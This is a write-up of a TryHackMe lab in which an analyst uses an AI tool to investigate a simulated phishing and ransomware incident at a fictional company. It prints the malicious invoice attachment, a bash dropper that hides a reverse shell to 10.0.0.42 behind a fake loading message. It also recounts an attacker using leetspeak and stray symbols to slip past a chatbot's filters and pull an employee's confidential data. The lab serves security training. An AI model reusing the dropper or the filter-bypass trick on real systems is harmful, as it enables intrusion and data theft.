# [ContAInment THM Write-up 2026](https://tryhackme.com/room/containment)
<br>

This is the first challenge on THM's new AI path. It's built to demonstrate how utilizing AI as a tool can help speed up an investigation.

The setup is you are a Security Analyst at a company called West Tech and you just got several red flags about suspicious activity coming from researcher Oliver Deer's computer and upon further investigation, there is an encrypted file and a ransom note on the desktop. Its up to us to trace the activity and contain it.

### Objectives:
#### 1.Identify how the attacker gained access
#### 2.Trace their actions
#### 3.Recover any stolen data
#### 4.Neutralise the threat
<br>
I first did some looking around to get an overview of the situation and in the instructions it says there should be a ransom note on the desktop and sure enough we have pwned.txt:

> Name: Oliver Deer
>
> DOB: 1990-04-11  
>
> Email: o.deer@west-tech.io
>
> Address: 41 Falkner Lane, Denver, CO  
>Oliver Deer
> Phone: (720) 555-0173
>
> Employee ID: WT-DEV-88112  
>
> Salary: $122,800 USD
>
> Medical: On optional wellness program; noted recent leave related to workplace burnout
>
> Internal Access: Firmware upload service, telemetry debug console, staging SFTP server
>
> Performance: Recent performance review indicates underperformance across key metrics. Management noted signs of disengagement and suspected intent to pursue external opportunities.
>
> Your AI was very helpful. Unfortunately, it also has a big mouth. Might want to patch that memory leak :')
> 
> 
> Maybe be more careful next time when clicking email attachments :') You left a password in one of those files I encrypted, can you remember which one? Public release in 48 hours if conditions unmet.
> 
> Don't test me. This isn’t the first time I’ve made something disappear from a company’s reputation overnight.
> 
> To resolve this discreetly, send **0.853 BTC** to the address below:
> 
> **Bitcoin Wallet:** 1Hacker7P2rUoGpA4H1XyDzXjfsqYbn9vQo
> 
> Once payment is confirmed, I’ll vanish. No follow-up, no trace, no leak.
> 
> Tick tock.
> 
> —  
> `/sys/bin/zero | ~rootedReaper`

According to the attacker he got the AI to leak data and he does appear to have a bunch of confidential data on Oliver Deer, so we can investigate his claims and try to work backwards from there.
I also noticed the 'Mail' folder in the home directory so I asked the AI to scan all the emails for phishing or malicious attachments. I ended up having to list all the files in the Mail folder with their full path for the AI to find them, but when it did it pointed me to '2025-06-17_invoice_required_review.eml'
> Subject: INVOICE - URGENT REVIEW REQUIRED
> From: billing@westteck-payments.com
> To: o.deer@westtech.internal
> Date: 2025-06-17
>
> Dear O.Deer,
>
> Please review the attached invoice for last quarter's procurement activity.
>
> Failure to respond in 24 hours will result in service suspension.
> 
> Attachment: invoice_payload.scr

 #### ✅Identify how the attacker gained access

I then went to downloads to check outthe contents of the attachment:

> cat << 'EOF' | sudo tee /home/o.deer/Downloads/invoice_payload.scr > /dev/null
> \#!/bin/bash
> \# Q3 Procurement Invoice Viewer - [Secured PDF - Do Not Share]
> 
> echo "Loading encrypted document... please wait."
> sleep 2
> 
> TMP_DIR="/tmp/.westproc"
> mkdir -p "$TMP_DIR"
> 
> \# Drop payload (simulated reverse shell trigger)
> cat << 'PAYLOAD' > "$TMP_DIR/.syncd.sh"
> \#!/bin/bash
> bash -i >& /dev/tcp/10.0.0.42/443 0>&1
> PAYLOAD
> 
> chmod +x "$TMP_DIR/.syncd.sh"
> nohup "$TMP_DIR/.syncd.sh" &>/dev/null &
>
> echo "Error: Failed to load document (corrupted file)."
> EOF
> 
> \# Make it executable
> sudo chmod +x /home/o.deer/Downloads/invoice_payload.scr

So this malicious script pretends to be opening files while it really creates a reverse shell and then sends an message saying it failed to load the documents.

I also used unzip to list the directories inside the zip file: 

>  unzip -l westtech_projects_encrypted.zip
>
> Archive:  westtech_projects_encrypted.zip
>
>   Length      Date    Time    Name
>
> \---------  ---------- -----   ----
>
>         0  2025-06-18 11:30   home/o.deer/westtech_projects/
>       251  2025-06-18 11:09   home/o.deer/westtech_projects/vault_tek_collab_agenda.doc
>       248  2025-06-18 11:09   home/o.deer/westtech_projects/internal_security_incident_233.json
>     14500  2025-06-18 11:10   home/o.deer/westtech_projects/thm_flags.txt
>       198  2025-06-18 11:09   home/o.deer/westtech_projects/prototype_plasma_launcher_test_logs.log
>       266  2025-06-18 11:09   home/o.deer/westtech_projects/email_export_april2025.eml
>      2220  2025-06-18 11:30   home/o.deer/westtech_projects/thm_flags_guide.txt
>       227  2025-06-18 11:09   home/o.deer/westtech_projects/project_chimera_specs.txt
>       161  2025-06-18 11:09   home/o.deer/westtech_projects/fusion_cell_mk3_blueprints.pdf
>
> \---------                     -------
>
>     18071                     9 files
So this is the data that was stolen, along with our THM flags. So we'll need to see if we can recover the zip's password.

Poking around some more, we also have a bunch of pcap logs of AI activity in the Documents folder, and upon listing them I noticed 'session_4444_dump.pcap' was quite a bit bigger than the rest, so I checked it out. Inside we see a conversation between the attacker and the AI, with a lot of leetspeak and random special characters thrown in to bypass the filters, but we can see a few attempts the attacker made before he was able to successfully gain access to Oliver Deer's info.
Another particularly interesting point is it looks like this attacker used the chatbox as a notepad, drafting his blackmail note and also an interesting line that says: 
> D@o~nt l^o@@s#e th!is lo$l o@r I%ll ha&ve no le*ve@@r@@a$g#e

Followed by what appears to be a password with garbage special characters thrown in.

So we try the password on the zip file, and sure enough it works!

 #### ✅Trace their actions
 #### ✅Recover any stolen data
 
Upon 'cat'ing the thm_flags.txt we see that it actually has 500 different flags! There's another file though 'thm_flags_guide.txt':
>You’ve successfully decrypted the encrypted archive from West Tech.
The experimental FEV logs, Vault-Tek alliance drafts, and prototype weapon designs are now **secured**.
Your decisive actions have ensured: the threat was contAIned.

#### ✅ Neutralise the threat

Then it goes on to tell use to use the AI's liberty_prime tool to sort out the flag that contains 3 prime numbers.
So this is pretty straight forward, we just give the AI the filepath, tell it what to look for, what for a few minutes and it returns our flag and we're good to go!
  
### Conclusion:
So yeah, this was a simple but fun demonstration of how AI can really speed up the investigation process when you have to dig through large amounts of material for clues or patterns.
